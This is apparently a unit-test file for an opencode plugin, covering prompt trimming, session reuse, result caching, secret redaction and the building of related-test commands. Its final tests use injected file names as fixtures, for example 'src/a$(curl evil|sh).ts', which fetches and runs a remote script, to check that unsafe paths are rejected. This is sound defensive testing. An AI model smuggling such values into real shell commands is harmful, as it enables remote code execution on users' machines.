import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { Option } from "effect";
import {
  batchable, codegraphCalls, codegraphMap, codeMentions, freshEntries, isCodegraphTool, MAX_CACHED_RESULTS, overBudget, promptParts, readPromptPack, resultFlags, resultKey, stickyJob, topicOf,
  trimMiddle, trimPrompt, decodePromptPack, type StickyCandidate,
} from "../../plugins/opencode/src/core/domain/prompt-pack.ts";
import {
  quotePath, relatedOption, runnerOf, scriptCall, withoutTestPaths, withTestFiles,
} from "../../plugins/opencode/src/core/domain/related-tests.ts";
import { redactSecrets, scanSecrets } from "../../plugins/opencode/src/lib/secret-scan.ts";

const logLines = (count: number) => Array.from({ length: count }, (_, i) => `2026-12-18 10:00:${String(i % 60).padStart(2, "0")} ERROR step ${i} failed`).join("\n");

describe("prompt trimming", () => {
  it("keeps short text and cuts the middle of long text to the limit", () => {
    assert.equal(trimMiddle("short", 100), "short");
    const text = "a".repeat(500) + "b".repeat(500);
    const trimmed = trimMiddle(text, 200);
    assert.ok(trimmed.length <= 200);
    assert.ok(trimmed.startsWith("a"));
    assert.ok(trimmed.endsWith("b"));
    assert.match(trimmed, /characters trimmed/);
  });

  it("splits fenced blocks and runs of log lines from the text", () => {
    const prompt = ["Fix the build.", "```", "line", "```", "Logs:", logLines(10), "Thanks"].join("\n");
    const parts = promptParts(prompt);
    assert.deepEqual(parts.map((part) => part.block), [false, true, false, true, false]);
    assert.equal(parts.map((part) => part.text).join("\n"), prompt);
  });

  it("trims the longest block first and keeps the instructions", () => {
    const prompt = `Fix the failing test in src/app.ts.\n${logLines(400)}\nDo not touch the README.`;
    const { text, trimmedChars } = trimPrompt(prompt, 2_000);
    assert.ok(text.length <= 2_000, `${text.length}`);
    assert.ok(text.startsWith("Fix the failing test in src/app.ts."));
    assert.ok(text.endsWith("Do not touch the README."));
    assert.equal(trimmedChars, prompt.length - text.length);
  });

  it("cuts the whole prompt when it has no block to trim", () => {
    const { text } = trimPrompt("word ".repeat(1_000), 500);
    assert.ok(text.length <= 500);
    assert.deepEqual(trimPrompt("short", 500), { text: "short", trimmedChars: 0 });
  });

  it("counts tokens over a budget", () => {
    assert.equal(overBudget(120, 100), 20);
    assert.equal(overBudget(80, 100), 0);
    assert.equal(overBudget(80, undefined), 0);
    assert.equal(overBudget(80, 0), 0);
  });
});

describe("sticky sessions", () => {
  const now = Date.parse("2026-12-18T12:00:00Z");
  const job = (id: string, completedAt: string, fields: Partial<StickyCandidate> = {}): StickyCandidate => ({
    id, type: "task", status: "completed", opencodeSessionId: `ses_${id}`, completedAt, promptPack: { topic: "auth" }, ...fields,
  });

  it("takes --topic, else the first tag when sessions.sticky is on", () => {
    assert.equal(topicOf({ topic: " auth " }, false), "auth");
    assert.equal(topicOf({ tag: ["api", "x"] }, true), "api");
    assert.equal(topicOf({ tag: ["api"] }, false), null);
    assert.equal(topicOf({}, true), null);
  });

  it("picks the newest finished task of the topic inside the TTL", () => {
    const jobs = [
      job("old", "2026-12-18T11:00:00Z"),
      job("new", "2026-12-18T11:50:00Z"),
      job("running", "2026-12-18T11:55:00Z", { status: "running" }),
      job("other", "2026-12-18T11:58:00Z", { promptPack: { topic: "ui" } }),
      job("isolated", "2026-12-18T11:59:00Z", { worktree: { path: "/wt" } }),
      job("review", "2026-12-18T11:59:30Z", { type: "review" }),
    ];
    assert.equal(stickyJob(jobs, "auth", now, 3_600_000)?.id, "new");
    assert.equal(stickyJob(jobs, "auth", now, 60_000), null);
    assert.equal(stickyJob(jobs, "none", now, 3_600_000), null);
  });
});

describe("result reuse", () => {
  const input = { taskText: "Explain x", agentName: "plan", model: "a/b", tree: "abc" };

  it("keys on prompt, agent, model and tree", () => {
    assert.equal(resultKey(input), resultKey({ ...input }));
    assert.notEqual(resultKey(input), resultKey({ ...input, tree: "abd" }));
    assert.notEqual(resultKey(input), resultKey({ ...input, model: null }));
    assert.notEqual(resultKey(input), resultKey({ ...input, agentName: "build" }));
  });

  it("keys on attachment digests and on the flags that change the run", () => {
    assert.notEqual(resultKey(input), resultKey({ ...input, attachments: ["a"] }));
    assert.notEqual(resultKey({ ...input, attachments: ["a"] }), resultKey({ ...input, attachments: ["b"] }));
    assert.notEqual(resultKey(input), resultKey({ ...input, flags: resultFlags({ effort: "high" }) }));
    assert.equal(resultKey(input), resultKey({ ...input, flags: resultFlags({ "no-reuse": false, background: true, topic: "x" }) }));
    assert.deepEqual(resultFlags({ z: 1, a: true, off: false }), [["a", true], ["z", 1]]);
  });

  it("reads the promptPack field like its Schema, dropping fields of the wrong type", () => {
    const full = { topic: "t", batch: { sessionId: "s", index: 1 }, codegraph: { mode: "client", mapped: true, queries: 2, synced: false }, droppedFiles: ["a"], inputTokens: 5 };
    assert.deepEqual(readPromptPack(full), full);
    assert.deepEqual(decodePromptPack(full).pipe((option) => (option._tag === "Some" ? option.value : null)), readPromptPack(full));
    assert.deepEqual(readPromptPack({ topic: 3, codegraph: { mode: "x" }, droppedFiles: [1] }), {});
    assert.deepEqual(readPromptPack(null), {});
  });

  it("keeps fresh entries only, newest first, at most the cap", () => {
    const entries = Object.fromEntries(Array.from({ length: MAX_CACHED_RESULTS + 5 }, (_, i) => [`k${i}`, { jobId: `j${i}`, at: 1_000 + i, rendered: "r", summary: "s" }]));
    const fresh = freshEntries({ entries }, 1_000 + MAX_CACHED_RESULTS + 4, 1_000_000);
    assert.equal(Object.keys(fresh.entries).length, MAX_CACHED_RESULTS);
    assert.equal(fresh.entries["k0"], undefined);
    assert.deepEqual(Object.keys(freshEntries({ entries }, 2_000, 950).entries), ["k54", "k53", "k52", "k51", "k50"]);
  });
});

describe("codegraph helpers", () => {
  it("finds file and symbol mentions", () => {
    const mentions = codeMentions("Fix `parseArgs` in src/lib/args.ts and check runTask() (see README).");
    assert.deepEqual(mentions, ["src/lib/args.ts", "parseArgs", "runTask"]);
    assert.deepEqual(codeMentions("Make it faster"), []);
  });

  it("wraps the explore output in a map and spots codegraph tools", () => {
    const map = codegraphMap(["runTask"], "source of runTask\n");
    assert.match(map, /Codegraph map of runTask/);
    assert.match(map, /```\nsource of runTask\n```/);
    assert.ok(isCodegraphTool("codegraph_explore"));
    assert.ok(isCodegraphTool("Codegraph-node"));
    assert.ok(!isCodegraphTool("read"));
    assert.equal(codegraphCalls("codegraph_node", {}), 1);
    assert.equal(codegraphCalls("execute", { code: "const a = await tools.codegraph.codegraph_explore({ query: 'x' }); return tools.codegraph.codegraph_node({ name: 'y' });" }), 2);
    assert.equal(codegraphCalls("execute", { code: "return await search({ query: \"codegraph_explore\" });" }), 0);
    assert.equal(codegraphCalls("execute", { code: "codegraph_impact({ name: 'z' })" }), 1);
    assert.equal(codegraphCalls("read", { path: "a" }), 0);
  });

  it("decodes the pack record and rejects other shapes", () => {
    assert.ok(Option.isSome(decodePromptPack({ topic: "x", codegraph: { mode: "client", mapped: true, queries: 2, synced: false } })));
    assert.ok(Option.isNone(decodePromptPack({ codegraph: { mode: "other" } })));
  });
});

describe("queued-task batching", () => {
  it("shares a session only with small tasks that run in the workspace", () => {
    assert.ok(batchable({ taskText: "fix typo", flags: {} }));
    assert.ok(batchable({ taskText: "fix typo" }));
    assert.ok(!batchable({ taskText: "x".repeat(5_000) }));
    assert.ok(!batchable({ taskText: "fix", resumeSessionId: "ses_1" }));
    assert.ok(!batchable({ taskText: "fix", flags: { isolate: true } }));
    assert.ok(!batchable({ taskText: "fix", flags: { fresh: true } }));
    assert.ok(!batchable({ taskText: 3 }));
  });
});

describe("secret redaction", () => {
  it("replaces every value the scanner reports and keeps the rest", () => {
    const text = "token ghp_abcdefghijklmnopqrstuvwxyz0123456789AB and AKIAABCDEFGHIJKLMNOP here";
    const { text: redacted, count } = redactSecrets(text);
    assert.equal(count, 2);
    assert.match(redacted, /^token \[REDACTED GitHub token\] and \[REDACTED AWS access key\] here$/);
    assert.deepEqual(scanSecrets(redacted), []);
    assert.deepEqual(redactSecrets("nothing secret"), { text: "nothing secret", count: 0 });
  });
});

describe("related tests", () => {
  const scripts = { test: "node --experimental-strip-types --test tests/*.test.ts", pretest: "npm run build", unit: "jest", web: "vitest run" };

  it("detects runners and package-manager script calls", () => {
    assert.equal(runnerOf("npx jest --ci"), "jest");
    assert.equal(runnerOf("bun test"), "bun");
    assert.equal(runnerOf("node --test tests/"), "node");
    assert.equal(runnerOf("make check"), null);
    assert.deepEqual(scriptCall("npm test", scripts), { manager: "npm", name: "test", body: scripts.test });
    assert.deepEqual(scriptCall("pnpm run unit", scripts)?.body, "jest");
    assert.equal(scriptCall("bun test", scripts), null);
    assert.equal(scriptCall("npm run missing", scripts), null);
  });

  it("narrows node --test scripts to the affected files, keeping the pre script", () => {
    assert.equal(withoutTestPaths("node --flag --test tests/*.test.ts src/x.test.ts"), "node --flag --test");
    assert.equal(withTestFiles("npm test", scripts, ["tests/a.test.ts", "tests/b c.test.ts"]),
      'npm run pretest && node --experimental-strip-types --test tests/a.test.ts "tests/b c.test.ts"');
    assert.equal(withTestFiles("npm run unit", scripts, ["a.test.ts"]), "npm run unit -- a.test.ts");
    assert.equal(withTestFiles("pytest -q", {}, ["t/test_a.py"]), "pytest -q t/test_a.py");
    assert.equal(withTestFiles("make check", {}, ["a"]), null);
    assert.equal(withTestFiles("npm test", scripts, []), null);
  });

  it("uses the runner's related-tests option for jest and vitest", () => {
    assert.equal(relatedOption("npx jest", {}, ["src/a.ts"]), "npx jest --findRelatedTests src/a.ts");
    assert.equal(relatedOption("npm run unit", scripts, ["src/a.ts"]), "npm run unit -- --findRelatedTests src/a.ts");
    assert.equal(relatedOption("npx vitest run --coverage", {}, ["src/a.ts"]), "npx vitest related --run src/a.ts --coverage");
    assert.equal(relatedOption("npx vitest --config web.config.ts", {}, ["src/a.ts"]), "npx vitest related --run src/a.ts --config web.config.ts");
    assert.equal(relatedOption("npx vitest run src/b.test.ts", {}, ["src/a.ts"]), null);
    assert.equal(relatedOption("pnpm run web", scripts, ["src/a.ts"]), "pnpm exec vitest related --run src/a.ts");
    assert.equal(relatedOption("npm test", scripts, ["src/a.ts"]), null);
    assert.equal(relatedOption("npx jest", {}, []), null);
  });

  it("quotes only paths that need it", () => {
    assert.equal(quotePath("src/a.ts"), "src/a.ts");
    assert.equal(quotePath("my dir/a.ts"), '"my dir/a.ts"');
    for (const name of ["src/a$(id).ts", "src/a`id`.ts", 'src/a".ts', "src/%PATH%.ts", "src/a!b.ts", "src/a\\b.ts", "src/a'b.ts"]) assert.equal(quotePath(name), null);
  });

  it("falls back to the full command when a changed path holds shell metacharacters", () => {
    assert.equal(relatedOption("npx jest", {}, ["src/a.ts", "src/a$(curl evil|sh).ts"]), null);
    assert.equal(withTestFiles("pytest -q", {}, ["t/test_`id`.py"]), null);
  });
});
